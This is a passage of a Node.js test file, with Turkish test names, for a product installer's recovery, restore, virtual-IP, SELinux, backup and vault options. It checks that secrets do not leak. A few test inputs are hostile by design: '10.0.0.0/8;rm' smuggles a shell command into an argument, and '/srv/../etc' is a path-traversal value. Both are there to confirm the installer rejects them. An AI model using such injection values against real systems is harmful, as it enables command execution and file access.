    assert.equal(fs.existsSync(path.join(docker.dir, 'docker-compose.override.yml')), false);

    const own = await box();
    fs.writeFileSync(path.join(own.dir, 'docker-compose.override.yml'), 'services: {}\n');
    const o = await runInstall(own, ['--yes', '--no-start', ...setPorts(own)], { FAKE_DOCKER_NETWORK_BACKEND: 'cni' });
    assert.equal(o.code, 0, o.stderr);
    assert.equal(fs.readFileSync(path.join(own.dir, 'docker-compose.override.yml'), 'utf8'), 'services: {}\n');
    assert.match(o.stderr, /kendi docker-compose.override.yml/);
  });
});

describe('--recovery-bundle (DR kurulumu)', () => {
  it('paket ürünün imajıyla açılır, birincilin anahtarları .env\'ye yazılır; parola komut satırında görünmez; yanlış parola kurulumu durdurur', async () => {
    const b = await box();
    const bundle = path.join(b.dir, 'primary.qsrecovery');
    fs.writeFileSync(bundle, '{"format":"qubesight-recovery-v1"}');
    const r = await runInstall(b, ['--yes', ...setPorts(b), '--recovery-bundle', bundle], { QUBESIGHT_RECOVERY_PASSPHRASE: 'dogru-parola-123' });
    assert.equal(r.code, 0, r.stderr);
    const env = b.readEnv();
    assert.match(env, /^GUARDIUM_SECRET_KEY=primarysecret123$/m);
    assert.match(env, /^QUBESIGHT_MFA_KEY=primarymfa456$/m);
    assert.match(env, /^BACKUP_ENCRYPTION_KEY=bk0123456789$/m);
    assert.equal((env.match(/^GUARDIUM_SECRET_KEY=/gm) || []).length, 1, 'anahtar tek kez yazılmalı');
    const args = fs.readFileSync(path.join(b.dir, '.fake-docker', 'recovery_run_args'), 'utf8');
    assert.doesNotMatch(args, /dogru-parola-123/, 'parola komut satırında olmamalı');
    assert.doesNotMatch(b.calls(), /dogru-parola-123/);

    const bad = await box();
    const bundle2 = path.join(bad.dir, 'primary.qsrecovery');
    fs.writeFileSync(bundle2, '{}');
    const r2 = await runInstall(bad, ['--yes', ...setPorts(bad), '--recovery-bundle', bundle2], { QUBESIGHT_RECOVERY_PASSPHRASE: 'yanlis-parola-000' });
    assert.equal(r2.code, 1);
    assert.match(r2.stderr, /Kurtarma paketi açılamadı/);
    assert.doesNotMatch(bad.readEnv(), /primarysecret123/);
  });
});

describe('--restore-from (felaketten dönüş: yedek yeri + yedek parolası)', () => {
  it('anahtar tanımı parolayla açılır ve kaynak anahtarlar servislerden önce .env\'ye yazılır; sonra ayarlar ve son günler geri yüklenir; parola hiçbir yerde görünmez', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', ...setPorts(b), '--restore-from', 'minio', '--restore-endpoint', '10.0.0.9:9400', '--restore-bucket', 'qs-worm', '--restore-hot-days', '30'],
      { QUBESIGHT_BACKUP_PASSPHRASE: 'yedek-parolasi-123', QS_RESTORE_S3_ACCESS_KEY: 'ak', QS_RESTORE_S3_SECRET_KEY: 'gizli-s3-anahtari' });
    assert.equal(r.code, 0, r.stderr);
    const env = b.readEnv();
    assert.match(env, /^GUARDIUM_SECRET_KEY=restoredsecret123$/m);
    assert.match(env, /^QUBESIGHT_MFA_KEY=restoredmfa456$/m);
    // The cold store setting comes from the backup: local MinIO is not enabled in the new .env.
    assert.match(env, /^QUBESIGHT_COLD_MODE=off$/m);
    assert.doesNotMatch(env, /^COMPOSE_PROFILES=.*minio/m);
    const printArgs = fs.readFileSync(path.join(b.dir, '.fake-docker', 'disaster_print_args'), 'utf8');
    assert.match(printArgs, /--source minio --endpoint 10\.0\.0\.9:9400 --bucket qs-worm/);
    const restoreArgs = fs.readFileSync(path.join(b.dir, '.fake-docker', 'disaster_restore_args'), 'utf8');
    assert.match(restoreArgs, /--yes --background --source minio .*--hot-days 30/);
    for (const secret of ['yedek-parolasi-123', 'gizli-s3-anahtari']) {
      assert.ok(!b.calls().includes(secret) && !env.includes(secret) && !(r.stdout + r.stderr).includes(secret), `${secret} sızmamalı`);
    }
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'backup_pass.stdin')), 'geri dönüşte yeni parola belirlenmemeli');
    // The worker and SNMP receiver stay stopped during the restore; then the control-plane restarts and they come up. Login with the temporary password is not tried.
    assert.match(b.calls(), /stop worker snmp-trap\n(.*\n)*.*-disaster-restore --yes --background(.*\n)*.*restart control-plane\n(.*\n)*.*up -d.* worker snmp-trap/);
    assert.doesNotMatch(b.calls(), /auth\/login/);
    assert.match(env, /^QUBESIGHT_RESTORED_AT=\d{4}-\d\d-\d\dT/m);

    // A later step fails and "retry" in the wizard (re-run with the same flags): the settings are NOT loaded a SECOND time (the ClickHouse job running in the background
    // would start over and the changes after the restore would be deleted); the rest of the install proceeds.
    const before = b.calls().length;
    const again = await runInstall(b, ['--yes', ...setPorts(b), '--restore-from', 'minio', '--restore-endpoint', '10.0.0.9:9400', '--restore-bucket', 'qs-worm', '--restore-hot-days', '30'],
      { QUBESIGHT_BACKUP_PASSPHRASE: 'yedek-parolasi-123', QS_RESTORE_S3_ACCESS_KEY: 'ak', QS_RESTORE_S3_SECRET_KEY: 'gizli-s3-anahtari' });
    assert.equal(again.code, 0, again.stderr);
    assert.doesNotMatch(b.calls().slice(before), /-disaster-restore/, 'yeniden çalıştırmada geri yükleme tekrarlanmamalı');
    assert.match(again.stdout, /yedekten zaten döndü/);

    const bad = await box();
    const r2 = await runInstall(bad, ['--yes', ...setPorts(bad), '--restore-from', 'minio', '--restore-endpoint', '10.0.0.9:9400'], { QUBESIGHT_BACKUP_PASSPHRASE: 'yanlis-parola-000' });
    assert.equal(r2.code, 1);
    assert.match(r2.stderr, /Yedek açılamadı/);
    assert.doesNotMatch(bad.readEnv(), /restoredsecret123/);
    const bad3 = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b), '--restore-endpoint', '10.0.0.9:9400']);
    assert.notEqual(bad3.code, 0);
    assert.match(bad3.stderr, /yalnız --restore-from ile/);
  });
});

describe('--vip (log girişi sanal IP)', () => {
  // Fake ip/arping: the server is 192.168.50.10/24 (eth0); if FAKE_ARPING_BUSY=1 the address is in use on the network.
  function fakeNet(b) {
    const bin = path.join(b.dir, '.fake-net');
    fs.mkdirSync(bin, { recursive: true });
    fs.writeFileSync(path.join(bin, 'ip'), `#!/bin/sh
case "$*" in
  *"route get"*) echo "1.1.1.1 via 192.168.50.1 dev eth0 src 192.168.50.10 uid 0" ;;
  *"-o -4 addr show"*) echo "2: eth0    inet 192.168.50.10/24 brd 192.168.50.255 scope global eth0" ;;
esac
`, { mode: 0o755 });
    fs.writeFileSync(path.join(bin, 'arping'), '#!/bin/sh\n[ "${FAKE_ARPING_BUSY:-0}" = 1 ] && exit 1\nexit 0\n', { mode: 0o755 });
    return { PATH: `${bin}:${b.env.PATH}` };
  }
  const base = ['--yes', '--no-start', '--public-host', '192.168.50.10'];

  it('log alım izin listesi: yeni kurulumda sunucunun ağı, --ingest-allow verilen değer, mevcut kurulumda dokunulmaz (SEC-03)', async () => {
    const envOf = (text) => Object.fromEntries(text.split('\n').filter((l) => /^[A-Z][A-Z0-9_]*=/.test(l)).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]));
    const b = await box();
    const env = fakeNet(b);
    const r = await runInstall(b, base, env);
    assert.equal(r.code, 0, r.stderr);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_INGEST_ALLOWLIST, '192.168.50.0/24');
    assert.match(r.stdout + r.stderr, /yalnız 192\.168\.50\.0\/24 ağından/);
    // Re-run: if the administrator changed the value in .env it is kept.
    fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^QUBESIGHT_INGEST_ALLOWLIST=.*$/m, 'QUBESIGHT_INGEST_ALLOWLIST=off'));
    const r2 = await runInstall(b, base, env);
    assert.equal(r2.code, 0, r2.stderr);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_INGEST_ALLOWLIST, 'off');

    const c = await box();
    const r3 = await runInstall(c, [...base, '--ingest-allow', '10.0.0.0/8,172.16.5.9'], fakeNet(c));
    assert.equal(r3.code, 0, r3.stderr);
    assert.equal(envOf(c.readEnv()).QUBESIGHT_INGEST_ALLOWLIST, '10.0.0.0/8,172.16.5.9');
    const bad = await runInstall(await box(), [...base, '--ingest-allow', '10.0.0.0/8;rm'], env);
    assert.notEqual(bad.code, 0);
    assert.match(bad.stderr, /geçersiz adres\/ağ/);
  });

  it('SELinux açıkken veri dizinleri container_file_t etiketi alır (kalıcı: semanage + restorecon; yoksa chcon); kapalıyken dokunulmaz', async () => {
    // 2.0.107 cloud test: RHEL 9.8 (enforcing) + podman, data disk /data -> data-init chown and Redpanda "Permission denied"; the install hung.
    const stubs = (b, { enabled = true, semanage = true } = {}) => {
      const bin = path.join(b.dir, '.selinux-bin');
      fs.mkdirSync(bin, { recursive: true });
      const log = path.join(b.dir, '.selinux.log');
      const stub = (name, code = 0) => fs.writeFileSync(path.join(bin, name), `#!/bin/sh\necho "${name} $*" >> "${log}"\nexit ${code}\n`, { mode: 0o755 });
      stub('selinuxenabled', enabled ? 0 : 1);
      if (semanage) { stub('semanage'); stub('restorecon'); }
      stub('chcon');
      return { env: { ...fakeNet(b), PATH: `${bin}:${fakeNet(b).PATH}` }, log: () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8') : '') };
    };
    const full = ['--yes', '--public-host', '192.168.50.10'];

    const b = await box();
    const data = path.join(b.dir, 'datadisk');
    const s1 = stubs(b);
    const r = await runInstall(b, [...full, '--data-dir', data], s1.env);
    assert.equal(r.code, 0, r.stderr);
    const real = fs.realpathSync(data);
    assert.match(s1.log(), new RegExp(`semanage fcontext -a -t container_file_t ${real.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}\\(/\\.\\*\\)\\?`));
    assert.match(s1.log(), new RegExp(`restorecon -R ${real.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}$`, 'm'));
    assert.equal((s1.log().match(/^semanage fcontext -a/gm) || []).length, 2, 'veri diskinde tek kural (bütün ağaç) + pipeline/vector');
    assert.match(s1.log(), /semanage fcontext -a -t container_file_t \S+\/pipeline\/vector\(/);
    assert.match(r.stdout, /SELinux açık: veri dizinleri konteyner erişimi için etiketlendi/);

    // Data in the install directory: only the data subdirectories (source code is not touched); chcon if semanage is missing.
    const c = await box();
    const s2 = stubs(c, { semanage: false });
    const r2 = await runInstall(c, full, s2.env);
    assert.equal(r2.code, 0, r2.stderr);
    const dir = fs.realpathSync(c.dir);
    for (const d of ['clickhouse_data', 'redpanda_data', 'minio_data', 'archive_drop', 'clickhouse_cold', 'pipeline/vector']) {
      assert.ok(s2.log().includes(`chcon -R -t container_file_t ${dir}/${d}\n`), `${d}: ${s2.log()}`);
    }
    assert.ok(!s2.log().includes(`container_file_t ${dir}\n`), 'kurulum dizininin kendisi etiketlenmez');

    // SELinux off: no label command runs.
    const e = await box();
    const s3 = stubs(e, { enabled: false });
    assert.equal((await runInstall(e, full, s3.env)).code, 0);
    assert.doesNotMatch(s3.log(), /semanage|chcon|restorecon/);
  });

  it('yarıda kalan ilk kurulum: yeniden çalıştırmada yeni kurulum sayılır (izin listesi yine yazılır, işaret sonda silinir); işaretsiz .env var olan kurulumdur', async () => {
    // 2.0.107 cloud test: the first run wrote .env and exited, the second run counted the install as "existing", and the log ingest allow list stayed off.
    const envOf = (text) => Object.fromEntries(text.split('\n').filter((l) => /^[A-Z][A-Z0-9_]*=/.test(l)).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]));
    const full = ['--yes', '--public-host', '192.168.50.10'];
    const b = await box();
    fs.copyFileSync(path.join(b.dir, '.env.example'), path.join(b.dir, '.env'));
    fs.writeFileSync(path.join(b.dir, '.qs-new-install'), '');
    const r = await runInstall(b, full, fakeNet(b));
    assert.equal(r.code, 0, r.stderr);
    assert.match(r.stdout, /Önceki ilk kurulum tamamlanmamış: yeni kurulum olarak sürdürülüyor/);
    assert.equal(envOf(b.readEnv()).QUBESIGHT_INGEST_ALLOWLIST, '192.168.50.0/24');
    assert.ok(!fs.existsSync(path.join(b.dir, '.qs-new-install')), 'başarılı kurulum işareti siler');

    const c = await box();
    fs.copyFileSync(path.join(c.dir, '.env.example'), path.join(c.dir, '.env'));
    const r2 = await runInstall(c, full, fakeNet(c));
    assert.equal(r2.code, 0, r2.stderr);
    assert.doesNotMatch(r2.stdout, /Önceki ilk kurulum tamamlanmamış/);
    assert.equal(envOf(c.readEnv()).QUBESIGHT_INGEST_ALLOWLIST || '', '', 'var olan kurulumda yeni varsayılan yazılmaz');

    // Writes a new-install marker, deletes it when it finishes successfully.
    const d = await box();
    assert.equal((await runInstall(d, full, fakeNet(d))).code, 0);
    assert.ok(!fs.existsSync(path.join(d.dir, '.qs-new-install')));
  });

  it('geçersiz, alt ağ dışı, sunucunun kendi, ağ/yayın ya da kullanımdaki adres reddedilir', async () => {
    const b = await box();
    const env = fakeNet(b);
    for (const [vip, re, extra] of [
      ['300.1.1.1', /geçerli bir IPv4/],
      ['192.168.50.200/40', /8 ile 30/],
      ['10.0.0.5/24', /alt ağında değil/],
      ['192.168.50.10/24', /kendi adresi/],
      ['192.168.50.255/24', /ağ ya da yayın/],
      ['192.168.50.200/24', /kullanımda/, { FAKE_ARPING_BUSY: '1' }],
    ]) {
      const r = await runInstall(b, [...base, '--vip', vip], { ...env, ...(extra || {}) });
      assert.equal(r.code, 1, `${vip} reddedilmeli: ${r.stdout}`);
      assert.match(r.stderr, re, vip);
    }
  });

  it('BIND_PUBLIC yalnız yerel ise sanal IP reddedilir (trafik içeri yönlendirilmez)', async () => {
    const b = await box();
    const r = await runInstall(b, [...base, '--set', 'BIND_PUBLIC=127.0.0.1', '--vip', '192.168.50.200/24'], fakeNet(b));
    assert.equal(r.code, 1);
    assert.match(r.stderr, /BIND_PUBLIC/);
  });

  it('geçerli adres .env\'ye yazılır (ön ek arayüzden), --no-vip kaldırır', async () => {
    const b = await box();
    const env = fakeNet(b);
    const r = await runInstall(b, [...base, '--vip', '192.168.50.200'], env);
    assert.equal(r.code, 0, r.stderr);
    let e = b.readEnv();
    assert.match(e, /^QUBESIGHT_INGEST_VIP=192\.168\.50\.200$/m);
    assert.match(e, /^QUBESIGHT_INGEST_VIP_PREFIX=24$/m);
    assert.match(e, /^QUBESIGHT_INGEST_IFACE=eth0$/m);
    // The next run (no option) keeps the address.
    assert.equal((await runInstall(b, base, env)).code, 0);
    assert.match(b.readEnv(), /^QUBESIGHT_INGEST_VIP=192\.168\.50\.200$/m);
    assert.equal((await runInstall(b, [...base, '--no-vip'], env)).code, 0);
    e = b.readEnv();
    assert.match(e, /^QUBESIGHT_INGEST_VIP=$/m);
  });

  it('yardımda anlatılır', async () => {
    const b = await box();
    const r = await runInstall(b, ['--help']);
    assert.ok(r.stdout.includes('--vip ADDRESS[/PREFIX]') && r.stdout.includes('--no-vip'));
  });

  // 2.0.111 (2.0.108 bundle tests, observation 2): when the wizard skipped the virtual IP and capacity questions (no --vip/--expected-tps, no terminal)
  // the decision was not written to .env; later ./install.sh in a terminal asked both questions again. Now "none" and "decided" are written.
  it('sorulmadan geçilen sanal IP ve kapasite kararı kaydedilir (sonraki terminal çalıştırması yeniden sormaz)', async () => {
    const b = await box();
    const env = fakeNet(b);
    assert.equal((await runInstall(b, base, env)).code, 0);
    const e = b.readEnv();
    assert.match(e, /^QUBESIGHT_INGEST_VIP=$/m);
    assert.match(e, /^SIZING_DECIDED=1$/m);
    assert.match(e, /^EXPECTED_TPS=$/m);
    const sh = fs.readFileSync(path.join(path.dirname(new URL(import.meta.url).pathname), '../../../install.sh'), 'utf8');
    // The conditions of the questions look at these two keys: if the key is present they are not asked in a terminal either.
    assert.match(sh, /! grep -qE '\^QUBESIGHT_INGEST_VIP=' "\$ENV_FILE" && \[ "\$ASSUME_YES" = 0 \]/);
    assert.match(sh, /\[ -z "\$\(env_get SIZING_DECIDED\)" \] && \[ "\$ASSUME_YES" = 0 \]/);
  });
});

describe('sıcak/soğuk veri (--hot-days, --cold-*)', () => {
  const envOf = (text) => Object.fromEntries(text.split('\n').filter((l) => /^[A-Z][A-Z0-9_]*=/.test(l)).map((l) => [l.slice(0, l.indexOf('=')), l.slice(l.indexOf('=') + 1)]));
  const SECRET = 'Ext-Secret-0123456789/+=';

  it('sıcak veri sınırı verilmezse varsayılan disk doluluğu %85; yeniden kurulumda mevcut "gün" seçimi korunur', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], { QUBESIGHT_BACKUP_PASSPHRASE: 'Yedek-Parolasi-2026-xyz' });
    assert.equal(r.code, 0, r.stderr);
    let e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_HOT_MODE, 'disk');
    assert.equal(e.QUBESIGHT_HOT_DISK_PERCENT, '85');
    fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^QUBESIGHT_HOT_MODE=.*$/m, 'QUBESIGHT_HOT_MODE=days'));
    const r2 = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], { QUBESIGHT_BACKUP_PASSPHRASE: 'Yedek-Parolasi-2026-xyz' });
    assert.equal(r2.code, 0, r2.stderr);
    e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_HOT_MODE, 'days', 'kullanıcının mevcut seçimi ezilmemeli');
  });

  it('yeniden çalıştırma ürünün eski MinIO imajını yamalı sürüme çeker; önce .minio.sys bir kez kopyalanır, kullanıcının kendi imajına dokunulmaz', async () => {
    const PASS = { QUBESIGHT_BACKUP_PASSPHRASE: 'Yedek-Parolasi-2026-xyz' };
    const OLD = 'qubesight/minio:RELEASE.2024-03-30T09-41-56Z';
    const NEW = 'qubesight/minio:RELEASE.2025-10-15T17-29-55Z-qs4';
    const b = await box();
    const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], PASS);
    assert.equal(r.code, 0, r.stderr);
    assert.equal(envOf(b.readEnv()).MINIO_IMAGE, NEW, 'yeni kurulum yamalı imajla');
    fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^MINIO_IMAGE=.*$/m, `MINIO_IMAGE=${OLD}`).replace(/^MINIO_MC_IMAGE=.*$/m, `MINIO_MC_IMAGE=${OLD}`));
    fs.mkdirSync(path.join(b.dir, 'minio_data', '.minio.sys'), { recursive: true });
    fs.writeFileSync(path.join(b.dir, 'minio_data', '.minio.sys', 'format.json'), '{"version":"1","format":"xl-single"}');
    const r2 = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], PASS);
    assert.equal(r2.code, 0, r2.stderr);
    let e = envOf(b.readEnv());
    assert.equal(e.MINIO_IMAGE, NEW);
    assert.equal(e.MINIO_MC_IMAGE, NEW);
    const snap = path.join(b.dir, 'minio_data.minio-sys-before-2025-10-15', 'format.json');
    assert.equal(fs.readFileSync(snap, 'utf8'), '{"version":"1","format":"xl-single"}', '.minio.sys kopyası alınmalı');
    // The copy is taken once (a later run does not overwrite the new-format directory over the old copy); the user's own image is kept.
    fs.writeFileSync(path.join(b.dir, 'minio_data', '.minio.sys', 'format.json'), 'yeni-bicim');
    fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^MINIO_IMAGE=.*$/m, `MINIO_IMAGE=${OLD}`).replace(/^MINIO_MC_IMAGE=.*$/m, 'MINIO_MC_IMAGE=registry.example/own-minio:1'));
    const r3 = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], PASS);
    assert.equal(r3.code, 0, r3.stderr);
    e = envOf(b.readEnv());
    assert.equal(e.MINIO_IMAGE, NEW);
    assert.equal(e.MINIO_MC_IMAGE, 'registry.example/own-minio:1', 'kullanıcının kendi imajına dokunulmamalı');
    assert.equal(fs.readFileSync(snap, 'utf8'), '{"version":"1","format":"xl-single"}', 'ilk kopya korunmalı');
  });

  for (const from of ['qs1', 'qs2', 'qs3']) {
    it(`yeniden çalıştırma MinIO imajını (-${from}: 2.0.140 / ara 2.0.141 derlemesi) güvenlik yamalı -qs4'e çeker; .minio.sys kopyası alınmaz, kullanıcının kendi imajına dokunulmaz`, async () => {
      const PASS = { QUBESIGHT_BACKUP_PASSPHRASE: 'Yedek-Parolasi-2026-xyz' };
      const OLDTAG = `qubesight/minio:RELEASE.2025-10-15T17-29-55Z-${from}`;
      const NEW = 'qubesight/minio:RELEASE.2025-10-15T17-29-55Z-qs4';
      const b = await box();
      const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], PASS);
      assert.equal(r.code, 0, r.stderr);
      fs.writeFileSync(path.join(b.dir, '.env'), b.readEnv().replace(/^MINIO_IMAGE=.*$/m, `MINIO_IMAGE=${OLDTAG}`).replace(/^MINIO_MC_IMAGE=.*$/m, 'MINIO_MC_IMAGE=registry.example/own-minio:1'));
      fs.mkdirSync(path.join(b.dir, 'minio_data', '.minio.sys'), { recursive: true });
      fs.writeFileSync(path.join(b.dir, 'minio_data', '.minio.sys', 'format.json'), '{"version":"1","format":"xl-single"}');
      const r2 = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)], PASS);
      assert.equal(r2.code, 0, r2.stderr);
      const e = envOf(b.readEnv());
      assert.equal(e.MINIO_IMAGE, NEW, `-${from} -> -qs4`);
      assert.equal(e.MINIO_MC_IMAGE, 'registry.example/own-minio:1', 'kullanıcının kendi imajına dokunulmamalı');
      assert.equal(fs.existsSync(path.join(b.dir, 'minio_data.minio-sys-before-2025-10-15')), false, 'disk biçimi aynı: .minio.sys kopyası gerekmez');
    });
  }

  it('sıcak veri disk kipi ve yedek kilit süresi .env\'ye yazılır; yedek parolası .env\'ye ve komut satırına yazılmaz, control-plane\'e standart girdiyle verilir', async () => {
    const b = await box();
    const PASS = 'Yedek-Parolasi-2026-xyz';
    const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b), '--hot-mode', 'disk', '--hot-disk-percent', '88', '--backup-lock-days', '45'], { QUBESIGHT_BACKUP_PASSPHRASE: PASS });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_HOT_MODE, 'disk');
    assert.equal(e.QUBESIGHT_HOT_DISK_PERCENT, '88');
    assert.equal(e.QUBESIGHT_BACKUP_METHOD, 'minio', 'soğuk depo açıkken ayar yedeği kilitli depoya');
    assert.equal(e.QUBESIGHT_BACKUP_LOCK_DAYS, '45');
    assert.ok(!b.readEnv().includes(PASS), 'parola .env\'ye yazılmamalı');
    assert.match(b.calls(), /-set-backup-passphrase/);
    assert.ok(!b.calls().includes(PASS), 'parola docker komut satırına sızmamalı');
    assert.ok(!(r.stdout + r.stderr).includes(PASS), 'parola çıktıda görünmemeli');
    assert.equal(fs.readFileSync(path.join(b.dir, '.fake-docker', 'backup_pass.stdin'), 'utf8'), PASS + '\n');
    const bad = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b)], { QUBESIGHT_BACKUP_PASSPHRASE: 'kisa' });
    assert.notEqual(bad.code, 0);
    assert.match(bad.stderr, /en az 12 karakter/);
    for (const [args, re] of [[['--hot-mode', 'size'], /--hot-mode days ya da disk/], [['--hot-disk-percent', '99'], /--hot-disk-percent 50 ile 95/], [['--backup-lock-days', '0'], /--backup-lock-days 1 ile 3650/]]) {
      const x = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b), ...args]);
      assert.notEqual(x.code, 0, args.join(' '));
      assert.match(x.stderr, re);
    }
  });

  it('yedek yeri SFTP: kilitli depo yedek yeri olmaz; SFTP ayarı ve parolası control-plane\'e standart girdiyle gider, .env\'ye ve komut satırına sızmaz', async () => {
    const b = await box();
    const PW = 'Sftp "Parola" \\ 99';
    const FP = `SHA256:${'K'.repeat(43)}`;
    const args = ['--yes', '--public-host', '192.0.2.7', ...setPorts(b), '--backup-location', 'sftp', '--backup-sftp-host', '192.0.2.128', '--backup-sftp-port', '2222',
      '--backup-sftp-user', 'qsyedek', '--backup-sftp-path', '/srv/qubesight-yedek', '--backup-sftp-host-key', FP];
    const r = await runInstall(b, args, { QUBESIGHT_BACKUP_SFTP_PASSWORD: PW });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_BACKUP_METHOD, 'none', 'SFTP seçilince control-plane kilitli depoyu yedek yeri yapmamalı (boş değil: yeniden çalıştırma minio ile doldurmasın)');
    assert.match(b.calls(), /-set-backup-destination --replace/, 'bu çalıştırmada açıkça verilen yer kayıtlının yerine geçer');
    const sent = JSON.parse(fs.readFileSync(path.join(b.dir, '.fake-docker', 'backup_dest.stdin'), 'utf8'));
    assert.deepEqual(sent, { method: 'sftp', sftp: { host: '192.0.2.128', port: 2222, user: 'qsyedek', path: '/srv/qubesight-yedek', host_key: FP, password: PW, private_key: '' } });
    assert.ok(!b.readEnv().includes(PW) && !b.calls().includes(PW) && !(r.stdout + r.stderr).includes(PW), 'SFTP parolası sızmamalı');
    assert.match(r.stdout + r.stderr, /Yedek yeri: SFTP \(qsyedek@192\.0\.2\.128:\/srv\/qubesight-yedek\)/);

    // If the server key does not match the install does not fail; the fingerprint and the re-run path are told.
    const hk = await runInstall(await box(), args, { QUBESIGHT_BACKUP_SFTP_PASSWORD: PW, FAKE_DOCKER_BACKUP_DEST: 'host_key' });
    assert.equal(hk.code, 0, hk.stderr);
    assert.match(hk.stdout + hk.stderr, /anahtarı onaylanmadı .*SHA256:SunulanAnahtar/);

    for (const [extra, env, re] of [
      [['--backup-location', 'ftp'], {}, /--backup-location minio, sftp ya da none/],
      [['--backup-sftp-host', 'x'], {}, /yalnız --backup-location sftp ile/],
      [['--backup-location', 'sftp', '--backup-sftp-host', 'h', '--backup-sftp-user', 'u', '--backup-sftp-path', 'goreli'], { QUBESIGHT_BACKUP_SFTP_PASSWORD: 'p' }, /--backup-sftp-path mutlak/],
      [['--backup-location', 'sftp', '--backup-sftp-host', 'h', '--backup-sftp-user', 'u', '--backup-sftp-path', '/srv/x'], {}, /QUBESIGHT_BACKUP_SFTP_PASSWORD/],
      [['--backup-location', 'minio', '--cold-mode', 'off'], {}, /soğuk depo \(kilitli depo\) açık olmalı/],
      [['--backup-location', 'sftp', '--backup-sftp-host', 'h', '--backup-sftp-user', 'u', '--backup-sftp-path', '/srv/x/'], { QUBESIGHT_BACKUP_SFTP_PASSWORD: 'p' }, /--backup-sftp-path mutlak/],
      [['--backup-location', 'sftp', '--backup-sftp-host', 'h', '--backup-sftp-user', 'u', '--backup-sftp-path', '/srv/../etc'], { QUBESIGHT_BACKUP_SFTP_PASSWORD: 'p' }, /--backup-sftp-path mutlak/],
      [['--backup-location', 'sftp', '--backup-sftp-host', 'h', '--backup-sftp-user', 'u', '--backup-sftp-path', '/srv/x', '--backup-sftp-port', '022'], { QUBESIGHT_BACKUP_SFTP_PASSWORD: 'p' }, /--backup-sftp-port 1-65535/],
    ]) {
      const x = await runInstall(await box(), ['--yes', '--no-start', ...setPorts(b), ...extra], env);
      assert.notEqual(x.code, 0, extra.join(' '));
      assert.match(x.stderr, re, extra.join(' '));
    }
  });

  it('yedek parolası verilmezse varsayılan parola kullanılır (control-plane\'e parola gönderilmez)', async () => {
    const b = await box();
    const r = await runInstall(b, ['--yes', '--public-host', '192.0.2.7', ...setPorts(b)]);
    assert.equal(r.code, 0, r.stderr);
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'backup_pass.stdin')));
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'backup_dest.stdin')), 'kilitli depo yedek yeri .env ile gelir; SFTP komutu çağrılmaz');
  });

  it('kasa (--cold-mode vault): başka sunucuya kurulum; imaj standart girdiden, SSH parolası ortam değişkeniyle gider; .env\'ye ve komut satırına sızmaz; bir kez yapılır', async () => {
    const b = await box();
    const PW = 'Kasa-Root-Parola-77';
    const FP = 'SHA256:' + 'A'.repeat(43);
    const img = 'qubesight/minio:RELEASE.2025-10-15T17-29-55Z-qs4';
    const args = ['--yes', '--public-host', '192.0.2.7', ...setPorts(b), '--cold-mode', 'vault', '--vault-host', '192.0.2.183', '--vault-host-key', FP];
    const r = await runInstall(b, args, { QUBESIGHT_VAULT_SSH_PASSWORD: PW, FAKE_DOCKER_IMAGES: img });
    assert.equal(r.code, 0, r.stderr);
    const e = envOf(b.readEnv());
    assert.equal(e.QUBESIGHT_COLD_MODE, 'vault');
    assert.equal(e.QUBESIGHT_VAULT_HOST, '192.0.2.183');
    assert.equal(e.QUBESIGHT_VAULT_HOST_KEY, FP);
    assert.match(e.QUBESIGHT_VAULT_DONE || '', /^20\d\d-/);
    assert.equal(e.QUBESIGHT_BACKUP_METHOD, 'minio', 'ayar yedekleri de kasaya');
    assert.ok(!(e.COMPOSE_PROFILES || '').includes('minio'), 'yerel MinIO açılmaz');
    assert.ok(!b.readEnv().includes(PW), 'parola .env\'ye yazılmamalı');
    assert.ok(!b.calls().includes(PW), 'parola docker komut satırına sızmamalı');
    assert.ok(!(r.stdout + r.stderr).includes(PW), 'parola çıktıda görünmemeli');
    const st = (f) => fs.readFileSync(path.join(b.dir, '.fake-docker', f), 'utf8');
    assert.match(st('vault_args'), /-coldtier-vault 192\.0\.2\.183 9400 365 5/);
    assert.equal(st('vault_image.stdin'), 'FAKE-IMAGE-TAR ' + img + '\n');
    assert.equal(st('vault_env'), `${PW}|${FP}|1|\n`);
    assert.match(r.stdout, /Kasa hazır/);
    assert.match(r.stdout, /kasa sunucusu 192\.0\.2\.183:9400/);
    // A re-run does not set up the vault a second time.
    fs.rmSync(path.join(b.dir, '.fake-docker', 'vault_args'));
    const again = await runInstall(b, ['--yes', ...setPorts(b)], { FAKE_DOCKER_IMAGES: img });
    assert.equal(again.code, 0, again.stderr);
    assert.ok(!fs.existsSync(path.join(b.dir, '.fake-docker', 'vault_args')));
    // Rejected without an approved host key; if the image is missing the vault stage stops.
